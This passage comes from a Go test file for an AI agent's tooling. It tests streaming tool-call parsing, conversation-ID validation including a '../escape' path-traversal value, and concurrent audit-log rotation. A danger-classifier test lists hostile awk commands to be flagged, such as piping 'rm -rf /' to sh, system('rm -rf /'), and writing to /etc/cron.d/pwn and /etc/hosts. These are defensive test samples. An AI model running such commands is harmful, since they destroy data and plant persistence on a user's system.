				`{"choices":[{"delta":{"tool_calls":[{"function":{"name":"b","arguments":"{\"y\":2}"}}]}}]}`,
				`{"choices":[{"delta":{},"finish_reason":"tool_calls"}]}`,
			},
			want: []struct{ id, name, args string }{
				{"", "a", `{"x":1}`},
				{"", "b", `{"y":2}`},
			},
		},
		{
			name: "standard_interleaved_explicit_indices",
			events: []string{
				`{"choices":[{"delta":{"tool_calls":[{"index":0,"id":"c0","function":{"name":"a","arguments":"{\"x\":"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"index":1,"id":"c1","function":{"name":"b","arguments":"{\"y\":"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"index":0,"function":{"arguments":"1}"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"index":1,"function":{"arguments":"2}"}}]}}]}`,
				`{"choices":[{"delta":{},"finish_reason":"tool_calls"}]}`,
			},
			want: []struct{ id, name, args string }{
				{"c0", "a", `{"x":1}`},
				{"c1", "b", `{"y":2}`},
			},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "text/event-stream")
				for _, ev := range tc.events {
					_, _ = fmt.Fprintf(w, "data: %s\n\n", ev)
				}
				_, _ = io.WriteString(w, "data: [DONE]\n\n")
			}))
			defer srv.Close()
			p, err := NewProvider(Config{Provider: OpenAI, BaseURL: srv.URL, Model: "m", APIKey: "k"})
			if err != nil {
				t.Fatal(err)
			}
			msg, err := p.Step(context.Background(), "sys", []Message{{Role: "user", Text: "hi"}}, nil)
			if err != nil {
				t.Fatal(err)
			}
			if len(msg.Calls) != len(tc.want) {
				t.Fatalf("got %d calls, want %d: %+v", len(msg.Calls), len(tc.want), msg.Calls)
			}
			for i, w := range tc.want {
				got := msg.Calls[i]
				if got.ParseError != "" || got.ID != w.id || got.Name != w.name || string(got.Input) != w.args {
					t.Errorf("call[%d] = {id:%q name:%q input:%s err:%q}, want {id:%q name:%q input:%s}",
						i, got.ID, got.Name, string(got.Input), got.ParseError, w.id, w.name, w.args)
				}
			}
		})
	}
}

func TestB016ConversationAtomicSaveAndConcurrentAuditRotation(t *testing.T) {
	// 1. Conversation.Save 必须校验 ValidConversationID
	dir := t.TempDir()
	for _, badID := range []string{"", "short", "../escape", "UPPERCASE-ID", "a/b/c/defgh"} {
		c := &Conversation{ID: badID}
		if err := c.Save(dir); err == nil {
			t.Errorf("B016 Conversation.Save(%q) 应拒绝无效 ID", badID)
		}
	}

	// 2. 并发 Save 同一有效对话 ID 不得因固定 .json.tmp 互相踩踏或遗留临时文件
	convID := NewID()
	var wg sync.WaitGroup
	errs := make(chan error, 16)
	for g := 0; g < 16; g++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			c := &Conversation{
				ID:       convID,
				Target:   "web",
				Messages: []Message{{Role: "user", Text: fmt.Sprintf("msg-%d", idx)}},
			}
			if err := c.Save(dir); err != nil {
				errs <- err
			}
		}(g)
	}
	wg.Wait()
	close(errs)
	for err := range errs {
		t.Fatalf("B016 并发原子保存不应报错：%v", err)
	}
	loaded, err := Load(dir, convID)
	if err != nil || len(loaded.Messages) != 1 {
		t.Fatalf("B016 并发保存后对话应完整可读：err=%v msgs=%+v", err, loaded)
	}
	ents, err := os.ReadDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range ents {
		if strings.Contains(e.Name(), ".tmp") {
			t.Fatalf("B016 原子保存后不应残留临时文件：%s", e.Name())
		}
	}

	// 3. AppendAudit 并发写入 + 触发多次轮转：零错误、无撕裂 JSON、不丢历史轮转文件
	oldMax := auditMax
	auditMax = 600
	t.Cleanup(func() { auditMax = oldMax })

	auditDir := filepath.Join(t.TempDir(), "audit")
	auditFile := filepath.Join(auditDir, "audit.jsonl")
	const workers = 6
	const perWorker = 20
	auditErrs := make(chan error, workers*perWorker)
	for w := 0; w < workers; w++ {
		wg.Add(1)
		go func(wid int) {
			defer wg.Done()
			for n := 0; n < perWorker; n++ {
				err := AppendAudit(auditFile, AuditEntry{
					Conv:     convID,
					Tool:     "run_command",
					Input:    fmt.Sprintf(`{"command":"echo worker-%d-seq-%d"}`, wid, n),
					Kind:     "echo",
					Decision: Approve,
				})
				if err != nil {
					auditErrs <- err
				}
			}
		}(w)
	}
	wg.Wait()
	close(auditErrs)
	for err := range auditErrs {
		t.Fatalf("B016 并发 AppendAudit + 轮转不应报错：%v", err)
	}

	readLines := func(p string) []AuditEntry {
		f, err := os.Open(p)
		if err != nil {
			t.Fatalf("打开审计文件 %s 失败：%v", p, err)
		}
		defer f.Close()
		var out []AuditEntry
		sc := bufio.NewScanner(f)
		for sc.Scan() {
			var e AuditEntry
			if err := json.Unmarshal(sc.Bytes(), &e); err != nil {
				t.Fatalf("审计文件 %s 存在损坏/撕裂行 %q：%v", p, sc.Text(), err)
			}
			out = append(out, e)
		}
		if err := sc.Err(); err != nil {
			t.Fatal(err)
		}
		return out
	}
	curEntries := readLines(auditFile)
	rotEntries := readLines(filepath.Join(auditDir, "audit-1.jsonl"))
	if len(curEntries) == 0 || len(rotEntries) < 2 {
		t.Fatalf("B016 轮转后的历史审计不应被覆盖为空或单行：cur=%d rotated=%d", len(curEntries), len(rotEntries))
	}

	// 4. rotateAudit 失败时 AppendAudit 应向上暴露轮转错误（同时不静默丢弃本次写入）
	badAuditDir := filepath.Join(t.TempDir(), "audit-rot-err")
	badAuditFile := filepath.Join(badAuditDir, "audit.jsonl")
	if err := os.MkdirAll(filepath.Join(badAuditDir, "audit-1.jsonl", "blocker"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(badAuditFile, []byte(strings.Repeat("{\"tool\":\"x\"}\n", 60)), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := AppendAudit(badAuditFile, AuditEntry{Conv: convID, Tool: "run_command", Decision: Approve}); err == nil {
		t.Fatal("B016 目标轮转路径无法替换时 AppendAudit 应返回错误")
	}
}

func TestP1_AwkDanger_TracksDoubleQuotedStrings(t *testing.T) {
	safeAwk := []string{
		`awk 'BEGIN{OFS="|"} {print $1,$2}' /var/log/app.log`,
		`awk '{print $1 "|" $2}' file`,
		`awk '{print $1 " | " $2}' file`,
		`awk -F '"' '{print $1 "|" $2}' file`,
		`awk 'BEGIN{OFS=" | "} {print $1, $2}' /var/log/app.log`,
		`awk '{print "escaped \" | \" quote"}' file`,
		`awk '{print "a|&b"}' file`,
		`awk '{print "a > \"/etc/hosts\""}' file`,
		`awk '{print $1 ">>" "/etc/hosts"}' file`,
		`gawk 'BEGIN{OFS="|"} {print $1,$2}' /var/log/app.log`,
	}
	for _, cmd := range safeAwk {
		if r := Danger(cmd); r != "" {
			t.Errorf("Danger 不应误杀合法 awk 命令 %q -> %q", cmd, r)
		}
		if r := AlwaysAsk(cmd); r != "" {
			t.Errorf("AlwaysAsk 不应误杀合法 awk 命令 %q -> %q", cmd, r)
		}
	}

	dangerAwk := []string{
		`awk 'BEGIN{print "rm -rf /" | "sh"}'`,
		`awk 'BEGIN{print "rm -rf /"|"sh"}'`,
		`awk 'BEGIN{print "x" |& "sh"}'`,
		`awk 'BEGIN{print "escaped \\" | "sh"}'`,
		`awk -F '"' 'BEGIN{print "rm -rf /" | "sh"}'`,
		`awk 'BEGIN{print "x" > "/etc/cron.d/pwn"}'`,
		`awk 'BEGIN{print "x" >> "/etc/hosts"}'`,
		`awk 'BEGIN{print "ok" > "/tmp/safe"; print "bad" > "/etc/hosts"}'`,
		`awk 'BEGIN{print "ok" > "/tmp/safe"; print "rm -rf /" | "sh"}'`,
		`awk 'BEGIN{system("rm -rf /")}'`,
		`awk 'BEGIN{"id" | getline x; print x}'`,
	}
	for _, cmd := range dangerAwk {
		if r := Danger(cmd); r == "" {
			t.Errorf("Danger 应继续拦截危险 awk 命令：%q", cmd)
		}
		if r := AlwaysAsk(cmd); r == "" {
			t.Errorf("AlwaysAsk 应继续拦截危险 awk 命令：%q", cmd)
		}
	}
}
